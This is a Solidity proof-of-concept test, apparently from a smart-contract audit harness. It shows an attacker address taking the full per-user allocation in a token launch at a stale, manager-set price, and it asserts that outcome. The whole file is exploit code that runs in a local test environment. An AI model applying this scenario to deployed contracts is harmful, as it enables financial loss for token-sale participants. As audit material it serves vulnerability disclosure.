// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_31_L01_r1 is ExhibitHarness {
    address internal attacker = address(0xA11CE);

    function exploit() internal override {
        _impact("token_decimals", 18);
        // Price is set manually by the manager; market movement is outside attacker control.
        _impact("cond_admin_action", 1);
        _impact("cond_specific_timing", 1);

        _setupLaunchGroup();

        _attacker(attacker);
        _measureToken(address(currency));

        _attackMaxParticipation();
    }

    function _attackMaxParticipation() private {
        uint256 tokenAmount = 3000 * 10 ** launch.tokenDecimals();
        bytes32 userId = keccak256("attacker-user");

        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: keccak256("attacker-participation"),
            userId: userId,
            userAddress: attacker,
            tokenAmount: tokenAmount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));

        vm.startPrank(attacker);
        currency.approve(address(launch), _getCurrencyAmount(testLaunchGroupId, address(currency), tokenAmount));
        launch.participate(req, sig);
        vm.stopPrank();

        uint256 got = launch.getUserTokensByLaunchGroup(testLaunchGroupId, userId);
        // Harmful outcome claimed: attacker captures the full per-user cap at the stale rate.
        assertEq(got, tokenAmount, "attacker did not receive max allocation at stale rate");
    }
}
